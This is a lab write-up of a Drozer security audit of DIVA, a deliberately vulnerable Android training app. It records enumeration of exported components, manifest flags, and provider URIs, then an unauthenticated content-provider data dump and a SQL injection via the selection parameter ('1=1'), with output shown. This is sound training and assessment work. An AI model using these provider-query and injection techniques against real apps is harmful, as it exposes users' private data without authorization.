# Android Security Audit — DIVA Application
## Lab Documentation & Evidence

**Application:** DIVA (Damn Insecure and Vulnerable App)  
**Package:** jakhar.aseem.diva  
**Version:** 1.0  
**Platform:** Android Emulator — Google sdk_gphone_x86 (Android 11)  
**Tool:** Drozer  

---


## 1. Environment Setup

### Context

Before running any Drozer commands, the ADB port must be forwarded from the host machine to the Android emulator. Drozer communicates with its agent running inside the emulator on port 31415.

### Command

```
adb forward tcp:31415 tcp:31415
```

### APK Installation

The DIVA APK was installed on the emulator using the following command:

```
adb install "C:\S2\programmation mobile\lab-mobile-security\00-scope\diva-beta.apk"
```

<img width="1418" height="218" alt="Screenshot 2026-05-15 183102" src="https://github.com/user-attachments/assets/a8868445-ce83-454c-907d-f02f91c7088b" />

**Output:**
```
Performing Streamed Install
Success
```

The installation confirms the APK was accepted by the emulator and is ready for analysis.

---

<img width="382" height="694" alt="Screenshot 2026-05-15 183901" src="https://github.com/user-attachments/assets/6b27421e-7568-4fd9-ae4f-ea7affd15e29" />

## 2. Drozer Connection

### Command

```
drozer console connect
```

### Output

<img width="793" height="577" alt="Screenshot 2026-05-15 184149" src="https://github.com/user-attachments/assets/9c453fb0-31f6-4b8a-8271-e96c01892b53" />

### Explanation

The Drozer console connected successfully to the emulator. The device ID `d0848bf0cbd25718` corresponds to the running emulator instance. The `dz>` prompt confirms the session is active and ready to accept module commands.

**Screenshot:** `screenshots/01_drozer_connection.png`

---

## 3. Package Discovery

### 3.1 List All Packages

**Command:**
```
dz> run app.package.list
```

**Explanation:**  
This command queries the Android package manager for all installed applications. The output includes both system packages and user-installed applications. The list was reviewed to locate the target application.
<img width="1568" height="649" alt="Screenshot 2026-05-15 185348" src="https://github.com/user-attachments/assets/9d744f8e-c435-4485-8dc9-456499604b22" />


---

### 3.2 Filter for Target Application

**Command:**
```
dz> run app.package.list -f diva
```


**Output:**
```
jakhar.aseem.diva (Diva)
```

**Explanation:**  
The `-f` flag filters the package list by a keyword. This confirms the DIVA application is installed and its full package identifier is `jakhar.aseem.diva`. This name is required for all subsequent Drozer commands targeting the application.
 <img width="575" height="105" alt="Screenshot 2026-05-15 185527" src="https://github.com/user-attachments/assets/345764a8-f27e-4b08-a451-46f4fc7107eb" />

---

### 3.3 Package Information

**Command:**
```
dz> run app.package.info -a jakhar.aseem.diva
```

**Output:**
```
Package: jakhar.aseem.diva
  Application Label: Diva
  Process Name: jakhar.aseem.diva
  Version: 1.0
  Data Directory: /data/user/0/jakhar.aseem.diva
  APK Path: /data/app/.../base.apk
  UID: 10170
  GID: [3003]
  Shared Libraries: [android.test.base.jar, org.apache.http.legacy.jar]
  Shared User ID: null
  Uses Permissions:
    - android.permission.WRITE_EXTERNAL_STORAGE
    - android.permission.READ_EXTERNAL_STORAGE
    - android.permission.INTERNET
    - android.permission.ACCESS_MEDIA_LOCATION
  Defines Permissions:
    - None
```
<img width="1488" height="542" alt="Screenshot 2026-05-15 185553" src="https://github.com/user-attachments/assets/b4158e25-bfa7-4bc3-be65-bb516b65e012" />

**Explanation:**  
This command retrieves the full metadata of the application as declared in its manifest. Key observations:

- The application requests broad storage and network permissions.
- `Defines Permissions: None` means the application declares no custom permissions to protect its own components. Any component it exports is therefore accessible without restriction by any other application on the device.
- GID 3003 corresponds to the `inet` group, granting raw network socket access.



---

## 4. Component Mapping

### 4.1 Exported Activities

**Command:**
```
dz> run app.activity.info -a jakhar.aseem.diva
```

**Output:**
```
Package: jakhar.aseem.diva
  jakhar.aseem.diva.MainActivity
    Permission: null
  jakhar.aseem.diva.APICredsActivity
    Permission: null
  jakhar.aseem.diva.APICreds2Activity
    Permission: null
```

**Explanation:**  
All three activities are exported with `Permission: null`. This means no permission is required to launch them externally. An attacker or a malicious application can send an intent directly to any of these activities and open them without going through the normal application flow. `APICredsActivity` and `APICreds2Activity` are particularly critical as their names indicate they display API credentials.

<img width="749" height="287" alt="Screenshot 2026-05-15 185629" src="https://github.com/user-attachments/assets/c119d28a-8a40-4382-a952-4a01c3430b49" />

---

### 4.2 Exported Services

**Command:**
```
dz> run app.service.info -a jakhar.aseem.diva
```

**Output:**
```
Package: jakhar.aseem.diva
  No exported services.
```

**Explanation:**  
The application exposes no exported services. This attack surface is not present in DIVA.

<img width="636" height="132" alt="Screenshot 2026-05-15 185658" src="https://github.com/user-attachments/assets/6b6663e9-6b7d-4b64-a686-6c86a57d78c2" />

---

### 4.3 Exported Broadcast Receivers

**Command:**
```
dz> run app.broadcast.info -a jakhar.aseem.diva
```

**Output:**
```
Package: jakhar.aseem.diva
  No matching receivers.
```

**Explanation:**  
The application registers no exported broadcast receivers. This attack surface is not present in DIVA.


---

### 4.4 Exported Content Providers

**Command:**
```
dz> run app.provider.info -a jakhar.aseem.diva
```

**Output:**
```
Package: jakhar.aseem.diva
  Authority: jakhar.aseem.diva.provider.notesprovider
    Read Permission:      null
    Write Permission:     null
    Content Provider:     jakhar.aseem.diva.NotesProvider
    Multiprocess Allowed: False
    Grant Uri Permissions: False
```

**Explanation:**  
The `NotesProvider` content provider is exported with both read and write permissions set to null. Any application on the device can query, insert, update, or delete data from this provider without holding any permission. The `Grant Uri Permissions: False` setting provides no additional URI-level access control.


---

## 5. Protection Verification

### 5.1 Manifest Analysis

**Command:**
```
dz> run app.package.manifest jakhar.aseem.diva
```

**Relevant Output:**
```xml
<application
    debuggable="true"
    allowBackup="true"
    targetSdkVersion="23">
```

**Explanation:**  
The manifest reveals two critical misconfigurations at the application level:

- `debuggable="true"`: Allows any user with ADB access to attach a debugger to the running process. This enables memory inspection, extraction of runtime secrets such as encryption keys and authentication tokens, and method hooking.
- `allowBackup="true"`: Allows the full application data directory to be extracted via `adb backup` without requiring root access. This includes SQLite databases, SharedPreferences, and all internal files.
- `targetSdkVersion="23"`: The application targets Android 6.0, released in 2015. It does not benefit from security hardening introduced in later Android versions, including stricter component export defaults introduced in API 31.

<img width="1032" height="780" alt="Screenshot 2026-05-15 190227" src="https://github.com/user-attachments/assets/8d7fae89-2ffe-4419-88c9-3cef9c0b8ee5" />

---

### 5.2 Activities with Intent Filters

**Command:**
```
dz> run app.activity.info -a jakhar.aseem.diva -i
```

**Output:**
```
Package: jakhar.aseem.diva
  jakhar.aseem.diva.MainActivity
    Permission: null
    Intent Filter:
      Actions:    android.intent.action.MAIN
      Categories: android.intent.category.LAUNCHER

  jakhar.aseem.diva.APICredsActivity
    Permission: null
    Intent Filter:
      Actions:    jakhar.aseem.diva.action.VIEW_CREDS
      Categories: android.intent.category.DEFAULT

  jakhar.aseem.diva.APICreds2Activity
    Permission: null
    Intent Filter:
      Actions:    jakhar.aseem.diva.action.VIEW_CREDS2
      Categories: android.intent.category.DEFAULT
```

**Explanation:**  
The `-i` flag reveals the intent filters registered for each activity. `APICredsActivity` and `APICreds2Activity` register custom actions (`VIEW_CREDS`, `VIEW_CREDS2`). Because these activities are exported with no permission, any application can send an explicit intent using these action strings to open them directly. Intent filters without permission enforcement do not provide any access control.

<img width="990" height="666" alt="Screenshot 2026-05-15 190304" src="https://github.com/user-attachments/assets/43b02908-a00e-4023-8438-aff661468eeb" />

---

### 5.3 Provider URI Discovery

**Command:**
```
dz> run scanner.provider.finduris -a jakhar.aseem.diva
```

**Output:**
```
Scanning jakhar.aseem.diva...
Got a response from content Uri:  content://jakhar.aseem.diva.provider.notesprovider/notes/
No response from content URI:     content://jakhar.aseem.diva.provider.notesprovider
Got a response from content Uri:  content://jakhar.aseem.diva.provider.notesprovider/notes
No response from content URI:     content://jakhar.aseem.diva.provider.notesprovider/

For sure accessible content URIs:
  content://jakhar.aseem.diva.provider.notesprovider/notes/
  content://jakhar.aseem.diva.provider.notesprovider/notes
```

**Explanation:**  
The scanner probes common URI patterns and records which ones return data. Two URIs respond successfully, confirming that the `/notes` endpoint is live and accessible without any authentication. The base authority URIs return no data but are referenced in the application bytecode.

<img width="1258" height="278" alt="Screenshot 2026-05-15 190442" src="https://github.com/user-attachments/assets/5b19f417-b28e-4a63-a5e2-51c7ae3e6d7e" />

---

### 5.4 URIs in Application Bytecode

**Command:**
```
dz> run app.provider.finduri jakhar.aseem.diva
```

**Output:**
```
Scanning jakhar.aseem.diva...
content://jakhar.aseem.diva.provider.notesprovider/notes/
content://jakhar.aseem.diva.provider.notesprovider
content://jakhar.aseem.diva.provider.notesprovider/notes
content://jakhar.aseem.diva.provider.notesprovider/
```

**Explanation:**  
This command decompiles the APK and searches the bytecode for hardcoded content URIs. Four URIs are found. Cross-referencing with the live scanner results shows that two of these URIs are active endpoints. The presence of hardcoded URIs in the bytecode confirms that the provider endpoints are intentionally used within the application logic and are not accidental exposures.


---

## 6. Exploitation Evidence

### 6.1 Unauthorized Data Read

**Command:**
```
dz> run app.provider.query content://jakhar.aseem.diva.provider.notesprovider/notes --vertical
```

**Output:**
```
  _id  1
title  office
 note  10 Meetings. 5 Calls. Lunch with CEO

  _id  2
title  home
 note  Buy toys for baby, Order dinner

  _id  3
title  holiday
 note  Either Goa or Amsterdam

  _id  4
title  Expense
 note  Spent too much on home theater

  _id  5
title  Exercise
 note  Alternate days running

  _id  6
title  Weekend
 note  b333333333333r
```

**Explanation:**  
The full contents of the notes database were retrieved without supplying any credentials or permissions. This confirms that the content provider exposes all stored user data to any caller. In a real application, this category of data would typically include private user information, internal notes, or sensitive business records.

<img width="1433" height="753" alt="Screenshot 2026-05-15 185926" src="https://github.com/user-attachments/assets/709b87a6-52d4-4ced-a4c9-899187231529" />

---

### 6.2 SQL Injection Confirmation

**Command:**
```
dz> run app.provider.query content://jakhar.aseem.diva.provider.notesprovider/notes --selection "1=1"
```

**Output:**
```
| _id | title    | note                                 |
| 1   | office   | 10 Meetings. 5 Calls. Lunch with CEO |
| 2   | home     | Buy toys for baby, Order dinner      |
| 3   | holiday  | Either Goa or Amsterdam              |
| 4   | Expense  | Spent too much on home theater       |
| 5   | Exercise | Alternate days running               |
| 6   | Weekend  | b333333333333r                       |
```

**Explanation:**  
The `--selection` parameter was used to inject a raw SQL condition (`1=1`) directly into the query. The database executed the condition and returned all records. This confirms that user-supplied input is passed to SQLite without parameterization or sanitization. A previous test with `1=1--` returned an error that exposed the full internal query structure, including the table name and sort order:

```
SELECT * FROM notes WHERE (1=1--) ORDER BY title
```

This error message constitutes an additional information disclosure vulnerability. An attacker can use the exposed query structure to craft more targeted injection payloads.

<img width="1275" height="291" alt="Screenshot 2026-05-15 190152" src="https://github.com/user-attachments/assets/808fab3f-5326-4224-83a6-01984e48fa15" />

---

## 7. Findings Summary

### Component Exposure Table

| Type | Component | Exported | Permission | Finding |
|---|---|---|---|---|
| Activity | MainActivity | Yes | None | Unprotected entry point |
| Activity | APICredsActivity | Yes | None | API credentials exposed |
| Activity | APICreds2Activity | Yes | None | API credentials exposed |
| Service | None | No | — | No finding |
| Receiver | None | No | — | No finding |
| Provider | NotesProvider | Yes | None (R+W) | Full data exposure + SQL injection |

### Application-Level Misconfigurations

| Flag | Value | Risk |
|---|---|---|
| debuggable | true | Memory inspection via ADB |
| allowBackup | true | Full data extraction via ADB |
| targetSdkVersion | 23 | Missing modern security controls |
| Defines Permissions | None | No component-level access control |

### Vulnerability Count by Severity

| Severity | Count |
|---|---|
| Critical | 4 |
| High | 3 |
| Medium | 2 |
| Low | 0 |

---
